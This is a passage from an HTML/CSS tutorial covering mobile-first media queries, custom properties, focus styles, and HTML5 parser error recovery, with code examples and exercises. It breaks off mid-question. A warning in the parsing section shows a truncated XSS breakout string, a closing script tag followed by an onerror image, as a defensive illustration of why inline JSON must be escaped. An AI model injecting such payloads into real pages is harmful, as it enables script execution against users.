- **Breakpoint Unit** `rem / em (Never px!)` <!-- great -->
- **Modern Range Syntax** `@media (width >= 48rem)` <!-- great -->
- **Touch vs Mouse Check** `(hover: hover) and (pointer: fine)` <!-- good -->
- **Off-By-One Gap (`767px` / `768px`)** `Sub-pixel `767.5px` Bug!` <!-- bad -->

**Responsive design** adapts layout, density, interaction affordances, and motion to the user's screen, input device, and operating-system accessibility preferences.

1. **Mobile-First Authoring (`width >= ...` Over `max-width`):** Normal flow already gives you a working single-column mobile layout for free! Author base styles for narrow viewports first, then layer multi-column enhancements inside `@media (width >= 48rem)` — avoiding writing complex Grid rules only to undo them all on mobile.
2. **Modern Media Queries Level 4 Range Syntax eliminates the `767.5px` Gap:**
   - Old `max-width: 767px` paired with `min-width: 768px` leaves a **`0.99px` dead zone** (`767.5px` happens frequently on fractional-DPR Windows/Android displays like `125%` or `175%` OS scaling!), where *neither* media query matches!
   - Range syntax `@media (width < 48rem)` and `@media (width >= 48rem)` is mathematically watertight with zero fractional gap.
3. **Why Breakpoints Belong in `rem` / `em`, Not `px`:** In `@media` conditions, `1rem` / `1em` evaluates against the **user's browser default font size**! If a low-vision user sets `20px` default text on an `800px` tablet, `@media (width >= 48rem)` waits until `48 × 20 = 960px` before splitting into cramped multi-columns, keeping the spacious single-column reading view at `800px`!
4. **Input Capability & User-Preference Media Features:**
   - `@media (hover: hover) and (pointer: fine)`: apply hover-only reveals only when a real mouse/trackpad is present (never hide critical actions behind `:hover` on touchscreens!).
   - `@media (prefers-color-scheme: dark)`: follow OS light/dark theme preference.
   - `@media (prefers-reduced-motion: reduce)`: disable parallax, auto-playing spin loops, and large sweeping translations for users with vestibular disorders (replace large slides with gentle short opacity crossfades or instant state updates).

```text
Example 1: Fractional DPR Dead-Zone Bug vs Level 4 Range Syntax

At 125% Windows display scaling, a window can measure `767.6px` CSS width:
  Legacy pair:
    @media (max-width: 767px) { ... }  --> FALSE (767.6 > 767)
    @media (min-width: 768px) { ... }  --> FALSE (767.6 < 768)  ==> NEITHER MATCHES (broken layout!)

  Modern range pair (48rem = 768px at 16px root):
    @media (width < 48rem)    { ... }  --> TRUE  (767.6 < 768)
    @media (width >= 48rem)   { ... }  --> FALSE                ==> EXACTLY ONE MATCHES ALWAYS!
```

> **Analogy** 🎚️
>
> **Picture it — thermostat hysteresis vs watertight threshold**
>
> Writing `max-width: 767px` and `min-width: 768px` is wiring a heater to turn off at `20°C` and an AC to turn on at `21°C` while forgetting what happens at `20.5°C` if both shut down the fan! Range operators `< 48rem` and `>= 48rem` partition the entire number line cleanly without a single dropped pixel.

> **Interactive animation:** `t14-media-queries`

```javascript
// Demonstrates why `rem` media queries protect large-font users on mid-sized tablets
function matchesMinRem(viewportPx, minRem, userDefaultFontPx) {
    return viewportPx >= minRem * userDefaultFontPx;
}

// 800px tablet with 48rem two-column breakpoint:
console.log(matchesMinRem(800, 48, 16)); // true  (16px default -> 768px threshold -> 2 columns)
console.log(matchesMinRem(800, 48, 20)); // false (20px large text -> 960px threshold -> keeps spacious 1 column!)
```

- **Strength — Let content dictate breakpoints, not specific phone models.** Drag DevTools responsive mode narrower until your layout looks cramped, and place a `rem` breakpoint there rather than memorizing yesterday's iPhone pixel width.
- **Weakness — Viewport `@media` cannot tell if a card sits in a narrow `280px` sidebar or a wide `900px` main feed.** Use `@media` for page-level shells and **Container Queries (`@container`, Topic 28)** for reusable components!

> **Warning**
>
> Never write `@media (prefers-reduced-motion: reduce) { * { transition: none !important; animation: none !important; } }` blindly if your app relies on `transitionend` or `animationend` JavaScript listeners — setting duration to `0.01ms` (`animation-duration: 0.01ms !important; transition-duration: 0.01ms !important;`) suppresses motion visually while still firing JS lifecycle events!

### Questions

1. Mobile-First App Shell Refactor Eliminating Fractional-Pixel Dead Zones and Hover Traps

```text
Scenario: Refactor a desktop-first card bar that:
  1. Uses `max-width: 767px` and `min-width: 768px` (breaking at `767.5px` on 125%-scaled Windows laptops).
  2. Hides the "Edit" action button at `opacity: 0` until `:hover`, making it unreachable on iPads and phones!
```

#### 1. Baseline: Split `px` Queries + Touch-Hostile Hover Gate **Dead Zone + Unreachable Mobile Action**

Touch devices have no continuous hover cursor, stranding `.edit-btn` invisible until accidental taps, while `767.5px` loses both layout blocks.

```html
<div class="project-bar">
    <h2>Billing Pipeline</h2>
    <button class="edit-btn-bug" type="button">Edit</button>
</div>
<!-- iPad / iPhone user: cannot see "Edit" button exist! Windows 125% scale @ 767.5px: neither @media applies! -->
```

```css
@media (min-width: 768px) {
    .project-bar { display: flex; justify-content: space-between; }
}
@media (max-width: 767px) {
    .project-bar { display: grid; gap: 8px; }
}
.edit-btn-bug {
    opacity: 0;
}
.project-bar:hover .edit-btn-bug {
    opacity: 1;
}
```

#### 2. Optimal: Mobile-First `rem` Range Query + `(hover: hover) and (pointer: fine)` + `:focus-visible` **Touch & Keyboard Safe**

Keep `.edit-btn` visible by default on all touchscreens, and opt into hover-fade progressive polish **only** inside `@media (hover: hover) and (pointer: fine)` — while revealing on `:focus-within` so keyboard `Tab` users always see it!

```html
<div class="project-bar">
    <h2>Billing Pipeline</h2>
    <button class="edit-btn" type="button">Edit</button>
</div>
<!-- Touch devices: Edit button always visible | Desktop mouse: fades in on hover | Keyboard Tab: visible via :focus-within -->
```

```css
/* Base mobile-first layout (< 48rem) */
.project-bar {
    display: grid;
    gap: 0.5rem;
}

@media (width >= 48rem) {
    .project-bar {
        display: flex;
        align-items: center;
        justify-content: space-between;
    }
}

/* Only hide behind hover when a real fine pointer exists, AND reveal on keyboard focus! */
@media (hover: hover) and (pointer: fine) {
    .edit-btn {
        opacity: 0;
        transition: opacity 150ms ease;
    }
    .project-bar:hover .edit-btn,
    .project-bar:focus-within .edit-btn {
        opacity: 1;
    }
}
```

> **Interactive animation:** `q14-responsive-hover-gate`

2. Motion-First Opt-In (`prefers-reduced-motion: no-preference`) Pattern

```text
Scenario: Write a toast slide-in rule that defaults to a calm instant opacity fade for reduced-motion users, and upgrades to a springy `translateY` slide ONLY when the user has not requested reduced motion.
```

#### 1. Baseline: Unconditional `translateY(24px)` Slide **Triggers Vestibular Discomfort**

Animating spatial translation unconditionally ignores OS accessibility settings.

```html
<div class="toast-unconditional is-open" role="status">Deployment succeeded</div>
```

```css
.toast-unconditional {
    opacity: 0;
    transform: translateY(24px);
    transition: opacity 220ms ease, transform 220ms ease;
}
.toast-unconditional.is-open {
    opacity: 1;
    transform: translateY(0);
}
```

#### 2. Optimal: Motion-Opt-In via `(prefers-reduced-motion: no-preference)` **Accessible by Default**

Author calm non-spatial opacity as the baseline, and layer spatial translation inside `@media (prefers-reduced-motion: no-preference)`.

```html
<div class="toast is-open" role="status">Deployment succeeded</div>
<!-- Reduced-motion OS setting: gentle 120ms fade, 0px movement | Standard OS setting: crisp slide + fade -->
```

```css
.toast {
    opacity: 0;
    transition: opacity 120ms ease;
}

.toast.is-open {
    opacity: 1;
}

@media (prefers-reduced-motion: no-preference) {
    .toast {
        transform: translateY(16px);
        transition:
            opacity 220ms ease,
            transform 220ms cubic-bezier(0.22, 1, 0.36, 1);
    }
    .toast.is-open {
        transform: translateY(0);
    }
}
```

---

<a id="15-custom-properties-transitions-and-states"></a>

## 15. Custom Properties, Pseudo-Classes & Transitions

### Theory

- **CSS Variable Scope** `DOM Cascade (Live!)` <!-- great -->
- **Keyboard Focus Selector** `:focus-visible` <!-- great -->
- **`transition: all 300ms`** `Animates Layout / Resize!` <!-- bad -->
- **Explicit Compositor Transition** `transform, opacity` <!-- great -->

**CSS Custom Properties** (`--token: value`, read via `var(--token, fallback)`) bring live, DOM-scoped reactive variables directly into the browser's cascade, pairing naturally with interactive state pseudo-classes and smooth CSS `transition` definitions.

1. **Custom Properties vs Preprocessor (`$sass`) Variables:**
   - Sass `$vars` compile away at build time and cannot see the DOM tree, media queries, or runtime JavaScript updates.
   - CSS `--vars` **inherit down the live DOM tree**: declaring `:root { --bg: #ffffff; }` and `[data-theme="dark"] { --bg: #0b0d10; }` re-themes every descendant component instantaneously without duplicating a single component selector!
   - **`var(--accent, #2dd4bf)` Fallback & Guaranteed-Invalid At Computed-Value Time:** The fallback (`#2dd4bf`) triggers when `--accent` is **unset**. Beware: if `--accent: 20px` is passed into `color: var(--accent, #2dd4bf)`, the parser accepts `var(...)` at parse time, discovers `20px` is invalid for `color` at **computed-value time** (after other cascade rules were already discarded!), and falls back to `inherit` / `initial` (`unset`), *not* `#2dd4bf`!
2. **Interactive State Pseudo-Classes:**
   - **`:focus` vs `:focus-visible`:** `:focus` shows an outline even on mouse clicks (tempting developers into the disastrous `outline: none` anti-pattern!). `:focus-visible` uses browser heuristics to display focus rings **always for keyboard `Tab` navigation** (and text inputs) while staying quiet on plain mouse clicks!
   - **`:focus-within`:** Matches a parent container (like a search bar wrapper or dropdown card) whenever *any* descendant inside it holds focus.
3. **Writing Crisp, Bug-Free `transition` Rules:**
   - **Never write `transition: all 300ms ease`!** `all` accidentally animates `width`, `padding`, and `font-size` during window resizes or class toggles, causing sluggish reflow jank. Always list exact properties: `transition: transform 180ms cubic-bezier(0.2, 0, 0, 1), background-color 150ms ease;`.
   - **Asymmetric Timing Feel:** Snappy UI enters/activates fast (`120–180ms ease-out`) so clicks feel responsive, and settles smoothly without sluggish linear easing.

```text
Example 1: Live DOM Scoping of CSS Custom Properties

:root                           --accent: #0284c7  (sky blue)
├── <button class="btn">        var(--accent)  ==> #0284c7
└── <section class="callout-danger">  --accent: #f43f5e  (rose override on subtree!)
    └── <button class="btn">    var(--accent)  ==> #f43f5e  (zero extra .btn-danger CSS needed!)
```

> **Analogy** 🔌
>
> **Picture it — building power outlets vs welded batteries**
>
> Hardcoding `#0284c7` into 80 rules welds fixed disposable batteries inside every lamp. Custom properties wire every lamp to a standard wall socket `var(--accent)`: flip one breaker switch on `<html data-theme="dark">` or on a single `.sidebar` room, and every lamp inside updates immediately.

> **Interactive animation:** `t15-custom-props-states`

```javascript
// Simulates CSS Custom Property lexical-DOM inheritance lookup + fallback resolution
function resolveCssVar(ancestorScopesBottomUp, propName, fallbackValue) {
    for (const scope of ancestorScopesBottomUp) {
        if (Object.prototype.hasOwnProperty.call(scope, propName)) {
            return scope[propName];
        }
    }
    return fallbackValue;
}

// Button inside dark card overrides root light surface without extra button selector
console.log(resolveCssVar([{ "--surface": "#1e293b" }, { "--surface": "#f8fafc" }], "--surface", "#ffffff"));
// #1e293b
console.log(resolveCssVar([{}, {}], "--accent", "#2dd4bf"));
// #2dd4bf
```

- **Strength — Parameterized components with zero class explosion.** Setting `--cols: 3` or `--hue: 172` on a container lets one clean CSS rule drive dozens of contextual variants.
- **Weakness — Untyped custom properties cannot interpolate inside `linear-gradient()` by default.** Because raw `--stop-color` is tokenized as an untyped token stream until registered with `@property` (Topic 38), browsers snap untyped gradient variables instantaneously unless typed via `@property`.

> **Warning**
>
> **Never write `*:focus { outline: none; }` without an immediate high-contrast `:focus-visible` replacement!** Stripping focus outlines blinds sighted keyboard users completely (they have zero way to tell which link or button `Enter` will activate) and violates WCAG 2.4.7 Level AA.

### Questions

1. Scoped Multi-Theme Button & Search Bar Using Custom Properties, `:focus-visible`, and `:focus-within`

```text
Scenario: Build a composite search pill (`<form>` containing an SVG search icon, borderless `<input>`, and "Run" `<button>`) that:
  1. Highlights the entire outer pill border when the inner input is focused (`:focus-within`).
  2. Shows crisp `:focus-visible` rings on the button for keyboard Tab without ugly mouse-click rings, and avoids `transition: all` jank.
  3. Supports Light, Dark, and Brand-Danger container overrides purely via custom properties.
```

#### 1. Baseline: `outline: none` + `transition: all` + Duplicated Theme Selectors **Broken Keyboard Focus + Resize Jank**

`outline: none` blinds keyboard users, `transition: all` animates box geometry during viewport resizes, and theme overrides duplicate every child selector.

```html
<form class="search-pill-bad" role="search">
    <input type="search" aria-label="Filter logs" />
    <button type="submit">Run</button>
</form>
<!-- Defect 1: Pressing Tab gives zero visual cue on Run button -->
<!-- Defect 2: Dragging window resize lags over 300ms due to transition: all -->
```

```css
.search-pill-bad input,
.search-pill-bad button {
    outline: none; /* WCAG 2.4.7 failure! */
    transition: all 300ms ease; /* Animates width on window resize! */
}
```

#### 2. Optimal: Tokenized Component + `:focus-within` Pill + Explicit Property Transitions **Accessible + Instant Themeable**

Define component tokens backed by root semantic tokens, highlight the composite wrapper with `:focus-within`, preserve `:focus-visible` on `<button>`, and list exact transitioned properties.

```html
<form class="search-pill" role="search">
    <svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" aria-hidden="true">
        <circle cx="11" cy="11" r="7" />
        <path d="M20 20l-3.5-3.5" />
    </svg>
    <input type="search" name="q" placeholder="service:auth status:500" aria-label="Filter logs" />
    <button type="submit">Run</button>
</form>
<!-- Focusing inner input highlights outer .search-pill border via :focus-within -->
<!-- Tabbing to Run button displays crisp 2px focus-visible ring -->
```

```css
:root {
    --pill-bg: #11151a;
    --pill-border: #28303a;
    --pill-accent: #2dd4bf;
}

[data-tone="danger"] {
    --pill-accent: #f43f5e; /* Re-themes subtree with zero component selector duplication */
}

.search-pill {
    display: flex;
    align-items: center;
    gap: 8px;
    padding: 6px 8px 6px 12px;
    background: var(--pill-bg);
    border: 1px solid var(--pill-border);
    border-radius: 999px;
    transition: border-color 150ms ease, box-shadow 150ms ease;
}

.search-pill:focus-within {
    border-color: var(--pill-accent);
    box-shadow: 0 0 0 3px rgb(45 212 191 / 0.18);
}

.search-pill input {
    flex: 1;
    min-inline-size: 0;
    border: 0;
    background: transparent;
    font-size: 1rem;
}
.search-pill input:focus {
    outline: none; /* Safe ONLY because parent .search-pill:focus-within draws a clear 3px focus ring! */
}

.search-pill button {
    padding: 6px 14px;
    border: 0;
    border-radius: 999px;
    background: var(--pill-accent);
    color: #042f2e;
    font-weight: 600;
    transition: transform 120ms ease, filter 120ms ease;
}
.search-pill button:hover {
    filter: brightness(1.08);
}
.search-pill button:active {
    transform: scale(0.97);
}
.search-pill button:focus-visible {
    outline: 2px solid #f8fafc;
    outline-offset: 2px;
}
```

> **Interactive animation:** `q15-focus-within-tokens`

2. Space-Toggle Trick vs Explicit Token Fallbacks in Component Variants

```text
Scenario: A component author sets `--card-pad: var(--density-pad);` expecting `padding: var(--card-pad, 24px)` to fall back to `24px` when `--density-pad` is undefined. Verify what `padding` actually resolves to and write the clean two-tier token fallback pattern.
```

#### 1. Baseline: Unbound Intermediate Variable Without Default **Resolves to Empty / Fallback Chain Trap**

If `--card-pad: var(--density-pad)` has no fallback on `--density-pad`, `--card-pad` itself becomes guaranteed-invalid (`initial`), which *does* trigger outer `var(--card-pad, 24px)` — whereas setting `--card-pad: ;` (an explicit empty space!) makes `--card-pad` **defined as empty whitespace**, bypassing `24px` completely!

```html
<div class="metric-box-bug">Active Nodes: 42</div>
<!-- With --card-pad: ; (empty value), var(--card-pad, 24px) evaluates to `padding: ;` (invalid -> 0px!) -->
```

```css
.metric-box-bug {
    --card-pad: ; /* Defined as valid empty token stream! */
    padding: var(--card-pad, 24px); /* Does NOT use 24px; padding becomes 0px! */
}
```

#### 2. Optimal: Explicit Private Component Token (`--_pad`) Reading Public API Token (`--card-pad`) **Self-Documenting & Safe**

Prefix internal implementation variables with `--_` (`--_pad: var(--card-pad, 1.5rem)`): consumers optionally set `--card-pad: 0.75rem` from outside while the component always has a rock-solid internal default.

```html
<div class="metric-box">Default Spacious (24px)</div>
<div class="metric-box is-compact">Compact Override (12px)</div>
<!-- Clean public CSS API: consumers only ever set --card-pad -->
```

```css
.metric-box {
    --_pad: var(--card-pad, 1.5rem);
    padding: var(--_pad);
    border: 1px solid #28303a;
    border-radius: 10px;
}

.is-compact {
    --card-pad: 0.75rem;
}
/* Computed padding: 24px default, 12px on .is-compact */
```

---

<a id="16-basic-recap"></a>

## 16. Basic Recap

### Theory

- **Topics Completed** `16 / 16 Basic` <!-- great -->
- **Layout Engines Mastered** `Flow · Flex · Grid` <!-- great -->
- **Accessibility Baseline** `Landmarks · Labels · Contrast · Focus` <!-- great -->
- **Next Level** `32 Advanced Deep Dives` <!-- good -->

Stop here for a breath — you now hold the complete **everyday mental model** of HTML and CSS. Every web interface you build at work reduces to these sixteen connected invariants:

1. **The Rendering Pipeline Invariant (Topic 1):** HTML builds the DOM + Accessibility Tree; render-blocking CSS builds the CSSOM; only visible nodes enter the Render Tree (`display: none` exits; `visibility: hidden` stays); `transform` and `opacity` animate on the GPU compositor without triggering Layout or Paint.
2. **The Document Skeleton Invariant (Topic 2):** `<!DOCTYPE html>` prevents Quirks Mode, `<html lang>` + `<meta charset="UTF-8">` + zoom-friendly `<meta name="viewport">` configure the engine, `crossorigin` prevents double font preloads, and `<script defer>` / `type="module"` eliminates parser blocking.
3. **The Semantic Structure Invariant (Topics 3–5):** Landmarks (`<header>`, `<nav>`, `<main>`, `<article>`, `<aside>`, `<footer>`), sequential headings (`h1 → h2 → h3`), `<a href>` for URLs vs `<button>` for actions, `<th scope>` data tables, intrinsic `width`/`height` + `srcset`/`sizes` media, and `<label for>` + `name` + `:user-invalid` forms deliver accessibility and zero-CLS resilience natively.
4. **The Cascade & Box Invariant (Topics 6–8):** Origin → Layers → Specificity `(A, B, C)` → Source Order resolves every rule conflict; `box-sizing: border-box` locks outer dimensions; vertical margins collapse only in normal block flow (contained by `display: flow-root`); `rem` respects user font preferences, `100dvh` adapts to mobile browser toolbars, and `clamp(rem, vw + rem, rem)` scales fluidly while preserving `200%` zoom.
5. **The Visual & Typographic Invariant (Topics 9–10):** `oklch()` keeps perceptual lightness uniform, normal text maintains `>= 4.5 : 1` contrast, nested cards use concentric `R_outer - padding` radii, `line-height` stays unitless (`1.5–1.7`), and prose measure caps around `65ch` with `text-wrap: balance` on headings.
6. **The Modern Layout & State Invariant (Topics 11–15):** `overflow: clip` + `align-self: start` keeps `position: sticky` working; Flexbox distributes 1D axes (`min-inline-size: 0` unlocks ellipsis truncation); CSS Grid solves 2D tracks (`minmax(0, 1fr)` prevents `<pre>` blowout and `repeat(auto-fit, minmax(min(100%, 240px), 1fr))` adapts intrinsically); `@media (width >= 48rem)` eliminates sub-pixel dead zones; and `--custom-properties` + `:focus-visible` + explicit property transitions power clean interactive states.

#### What You Can Build Confidently Right Now

1. **Zero-CLS, Lighthouse-100 marketing pages and documentation sites** with responsive AVIF/WebP `<picture>` art direction, accessible landmark outlines, and fluid `clamp()` typography.
2. **Accessible multi-step forms and data tables** with mobile virtual-keyboard hints (`inputmode`, `autocomplete`), `:user-invalid` feedback, and responsive horizontal scroll regions.
3. **Multi-panel application dashboards** combining sticky navigation, 2D CSS Grid shells, intrinsic `auto-fit` card matrices, 1D Flexbox toolbars, and instant light/dark `--token` theme switching.

```text
Basic Level Decision Map — Which Tool Solves Which Daily Job?

1. "What is this piece of content?"     --> Semantic HTML (<main>, <article>, <button>, <label>, <th scope>)
2. "Which competing CSS rule wins?"     --> Cascade: Origin -> @layer -> Specificity (A,B,C) -> Source Order
3. "One row/column of variable items?"  --> Flexbox (display: flex; gap; min-inline-size: 0)
4. "2D rows + columns aligned together?"--> CSS Grid (minmax(0, 1fr); repeat(auto-fit, minmax(min(100%, X), 1fr)))
5. "Animate smoothly at 60-120fps?"     --> transform & opacity + prefers-reduced-motion: no-preference
```

> **Tip**
>
> Ready to look **under the hood** of the browser engine? Continue into **Level 2 — Advanced** (Topics 17–48) to master HTML5 parser error recovery, the Accessibility Tree & roving `tabindex`, native `<dialog>` & Popover top-layer UI, inline SVG coordinate math, `@layer` & `@scope`, `:has()`, BFC & stacking context `z-index` traps, `subgrid`, `@container` queries, CSS Anchor Positioning, scroll-driven animations & View Transitions, FLIP & `content-visibility` performance, OKLCH `color-mix()`, `@property` design tokens, Shadow DOM, security, and DevTools diagnostics.

---

<a id="advanced"></a>

## Advanced

Deep browser internals, WCAG accessibility engineering, modern CSS cascade architecture, formatting and stacking contexts, container queries, anchor positioning, compositor performance, perceptual color science, design token systems, security, and production diagnostics.

<a id="unit-4"></a>

## Unit 4 — Deep HTML Internals, Accessibility (a11y) & Native Interactive UI

How the HTML5 state machine parses malformed markup, how the browser computes the Accessibility Tree and focus order, and how `<dialog>`, Popover, and inline SVG replace heavy JavaScript UI libraries.

---

<a id="17-html-parsing-and-content-models"></a>

## 17. HTML5 Parsing, Content Models & Error Recovery

### Theory

- **HTML5 Parse Crashes** `0 (Deterministic Recovery)` <!-- great -->
- **`<p>` Content Model** `Phrasing Only` <!-- ok -->
- **`<p><div>…</div></p>` Result** `3 Sibling Nodes!` <!-- bad -->
- **Void Elements (`<img>`, `<input>`)** `0 Children Allowed` <!-- good -->

Unlike strict XML parsers that halt with a fatal syntax screen on a single unclosed tag, the **WHATWG HTML5 Parsing Specification** defines an exact **80-state Tokenizer + 23-mode Tree Construction state machine** with deterministic error recovery across every browser engine. Knowing its content-model rules prevents mysterious DOM mutations, broken CSS child selectors, and SSR hydration mismatches.

1. **Five Core Element Categories & Content Models:**
   - **Void Elements (`area`, `base`, `br`, `col`, `embed`, `hr`, `img`, `input`, `link`, `meta`, `source`, `track`, `wbr`):** Self-contained leaves that **can never have child nodes or closing tags**. Writing `<input>Label</input>` parses `"Label"` as a *sibling* outside `<input>` and drops `</input>`!
   - **Raw-Text & Escapable Raw-Text (`<script>`, `<style>` vs `<textarea>`, `<title>`):** Inside `<script>`, the tokenizer ignores `<div>` completely and only exits when it sees `</script>`. Inside `<textarea>`, tags are treated as literal text *while character references like `&amp;` are still decoded*.
   - **Phrasing Content (`<span>`, `<a>`, `<strong>`, `<code>`, `<img>`):** Inline-level prose tokens allowed inside `<p>`.
   - **Flow Content (`<div>`, `<section>`, `<ul>`, `<table>`, `<pre>`, plus phrasing):** General body blocks.
   - **Interactive Content (`<a>`, `<button>`, `<input>`, `<select>`, `<details>`):** **Interactive elements must NEVER nest inside one another!** Nesting `<button>` inside `<a href>` (or `<a>` inside `<a>`) forces the parser to eject/close the outer interactive element prematurely!
2. **Implicit Tag Closing (`<p><div>Hi</div></p>` Hydration Trap):** Because `<p>` only permits *phrasing* content, the moment the tree builder encounters `<div>` (or `<ul>`, `<table>`, `<h2>`, `<pre>`) while a `<p>` is on the stack of open elements, it **implicitly closes `</p>`** before inserting `<div>` — and when the trailing `</p>` arrives at the end, the parser synthesizes a *second* empty `<p></p>` after `<div>`!
3. **Foster Parenting Inside `<table>` & Adoption Agency Algorithm:**
   - If stray text or a `<span>` is placed directly inside `<table>` outside `<tr>`/`<td>`, the **Foster Parenting** rule hoists that stray node *out above the entire `<table>`* in the DOM!
   - If inline tags mis-nest (`<b>Bold <i>Both</b> Italic</i>`), the **Adoption Agency Algorithm** clones `<i>` so the DOM remains a valid tree (`<b>Bold <i>Both</i></b><i> Italic</i>`).

```text
Example 1: What the HTML5 Tree Builder Actually Produces for `<p>Intro <div>Box</div></p>`

Author wrote (invalid nesting):
  <p>Intro <div>Box</div></p>

Browser DOM actually constructed (3 sibling nodes — breaks `.prose p > *` & crashes SSR hydration!):
  ├── <p>Intro </p>      <-- auto-closed when <div> start token arrived!
  ├── <div>Box</div>     <-- inserted as SIBLING of <p>, not child!
  └── <p></p>            <-- stray closing </p> triggers an empty phantom paragraph!
```

> **Analogy** 🛤️
>
> **Picture it — self-switching railway yard**
>
> An XML parser is a train that slams emergency brakes and evacuates passengers the moment a switch looks crooked. The HTML5 parser is an automated railway yard with welded safety switches: try to drive a double-decker freight car (`<div>`) into a low-clearance pedestrian tunnel (`<p>`), and the yard automatically seals the tunnel behind you, routes the freight car onto the adjacent outdoor track, and opens an empty stub tunnel at the far end.

> **Interactive animation:** `t17-html5-parser`

```javascript
// Simulates HTML5 Tree Builder implicit `<p>` closing and stray `</p>` recovery
function simulateParagraphParse(tokens) {
    const dom = [];
    let openP = null;
    const closesP = new Set(["div", "section", "ul", "table", "h2", "pre"]);
    for (const tok of tokens) {
        if (tok === "<p>") {
            if (openP) dom.push(openP);
            openP = { tag: "p", children: [] };
        } else if (tok === "</p>") {
            if (openP) {
                dom.push(openP);
                openP = null;
            } else {
                dom.push({ tag: "p", children: [] }); // Stray </p> synthesizes empty <p></p>!
            }
        } else if (tok.startsWith("<") && !tok.startsWith("</")) {
            const tag = tok.slice(1, -1);
            if (openP && closesP.has(tag)) {
                dom.push(openP);
                openP = null;
            }
            dom.push({ tag });
        } else if (!tok.startsWith("</") && openP) {
            openP.children.push(tok);
        }
    }
    if (openP) dom.push(openP);
    return dom.map((n) => (n.children ? `p(${n.children.join("")})` : n.tag));
}

console.log(JSON.stringify(simulateParagraphParse(["<p>", "<div>", "</div>", "</p>"])));
// ["p()","div","p()"]
```

- **Strength — Universal cross-browser determinism.** Blink, Gecko, and WebKit implement the exact same WHATWG state transitions, so even malformed legacy HTML produces an identical DOM everywhere.
- **Weakness — Silent tree rewriting breaks SSR hydration and CSS combinators.** Server-rendered `<p><div class="badge">New</div></p>` splits into three siblings in the browser before client JS boots, throwing hydration mismatch errors and breaking `p .badge` descendant selectors!

> **Warning**
>
> Never embed a raw `"</script>"` string literal inside an inline `<script>` JSON payload (e.g., `window.__DATA__ = {"bio": "</script><img onerror=...>"}`)! The HTML tokenizer works at the **character level before JS parses quotes**, so `</script>` closes the script block immediately and executes the rest as live HTML XSS! Escape `<` as `\u003c` in inline JSON payloads.

### Questions

1. Fix an SSR Hydration Crash & Broken CSS Selector Caused by Block-in-`<p>` Auto-Closing

```text
Scenario: A tooltip component renders `<div class="tooltip-box">` inside a rich-text `<p>` wrapper: `<p class="lead"> Hover <span class="trigger">SLA<div class="tooltip-box">99.99%</div></span> for details. </p>`.
Bug: Browser splits `<p class="lead">` right before `<div class="tooltip-box">`, leaving `" for details. "` outside `.lead` in a plain unstyled text node followed by an empty `<p></p>`! Fix the markup so content models stay 100% valid.
```

#### 1. Baseline: Flow `<div>` Nested Inside Phrasing `<p>` **Parser Splits `<p>` + Orphan Text**

`<div>` forces `<p>` (and intermediate `<span>`) to close prematurely during HTML parsing.

```html
<!-- Invalid HTML5 content model: <div> is Flow content, forbidden inside <p>! -->
<p class="lead">
    Hover
    <span class="trigger">SLA<div class="tooltip-box">99.99% uptime</div></span>
    for details.
</p>
<!-- Actual DOM created: <p class="lead">Hover <span class="trigger">SLA</span></p><div class="tooltip-box">...</div>" for details."<p></p> -->
```

```css
.lead .tooltip-box {
    /* NEVER MATCHES! Parser ejected .tooltip-box outside p.lead! */
    background: #1e293b;
}
```

#### 2. Optimal: Phrasing `<span role="tooltip">` Inside `<p>` (or `<div class="lead">` Flow Wrapper) **Intact Tree + Zero Hydration Error**

Use phrasing elements (`<span>`) inside `<p>` and style `.tooltip-box` with `display: block` / `position: absolute` in CSS — HTML content models care strictly about **element tags**, never CSS `display` values!

```html
<!-- Valid phrasing hierarchy inside <p>: CSS can freely set span.tooltip-box to display: block -->
<p class="lead">
    Hover
    <span class="trigger" tabindex="0" aria-describedby="sla-tip">
        SLA
        <span id="sla-tip" class="tooltip-box" role="tooltip">99.99% uptime</span>
    </span>
    for details.
</p>
<!-- Actual DOM: 1 intact <p class="lead"> containing all phrasing children; .lead .tooltip-box matches! -->
```

```css
.trigger {
    position: relative;
    border-bottom: 1px dashed #38bdf8;
}

.lead .tooltip-box {
    position: absolute;
    inset: auto auto calc(100% + 6px) 0;
    display: none;
    inline-size: max-content;
    padding: 6px 10px;
    border-radius: 6px;
    background: #1e293b;
}

.trigger:hover .tooltip-box,
.trigger:focus-visible .tooltip-box {
    display: block;
}
```

> **Interactive animation:** `q17-parser-autoclose`

2. Card With Both Primary Link Navigation and Secondary "Bookmark" Button (No Nested Interactive Elements!)

```text
Scenario: An article card should navigate to `/posts/subgrid` when clicked anywhere on the card, AND contain an independent `<button>` in the corner to bookmark the post.
Trap: Wrapping `<a href="/posts/subgrid">...<button>Bookmark</button></a>` violates HTML5's "no interactive content inside <a>" rule and confuses screen readers & click bubbling!
Solve this with valid sibling markup and the stretched-link (`::after`) CSS pattern.
```

#### 1. Baseline: `<button>` Nested Inside `<a href>` **Invalid Interactive Nesting**

Nesting `<button>` inside `<a>` fails HTML validation, causes unpredictable click-navigation on button presses, and merges both controls into one confusing screen-reader announcement.

```html
<!-- INVALID HTML5: interactive <button> inside interactive <a> -->
<a class="post-card-bug" href="/posts/subgrid">
    <h3>Mastering Subgrid</h3>
    <button type="button">Bookmark</button>
</a>
<!-- Clicking Bookmark triggers navigation to /posts/subgrid unless JS stopPropagation/preventDefault hacks intervene -->
```

```css
.post-card-bug {
    display: block;
    padding: 16px;
}
```

#### 2. Optimal: Heading `<a>` With Stretched `::after` Overlay + Elevated Sibling `<button>` **Valid HTML + Full-Card Click**

Keep `<a href>` inside `<h3>` only, expand `a::after { content: ""; position: absolute; inset: 0; }` across the `position: relative` card, and lift the sibling `<button>` above `::after` with `position: relative; z-index: 1`!

```html
<article class="post-card">
    <h3><a class="card-primary-link" href="/posts/subgrid">Mastering Subgrid</a></h3>
    <p>Align nested card tracks across rows cleanly.</p>
    <button class="bookmark-btn" type="button" aria-pressed="false" aria-label="Bookmark Mastering Subgrid">
        Bookmark
    </button>
</article>
<!-- DOM & a11y: two distinct, non-nested interactive controls in natural Tab order! -->
<!-- Mouse UX: entire card surface clicks the <a> link, while Bookmark button intercepts its own clicks cleanly -->
```

```css
.post-card {
    position: relative;
    padding: 16px;
    border: 1px solid #28303a;
    border-radius: 10px;
}

/* Stretches the link's hit target across the entire relative .post-card */
.card-primary-link::after {
    content: "";
    position: absolute;
    inset: 0;
    border-radius: inherit;
}

/* Sits one layer above .card-primary-link::after inside the card */
.bookmark-btn {
    position: relative;
    z-index: 1;
}
```

3. Prevent Inline `<script type="application/json">` State Payload XSS Ejection

```text
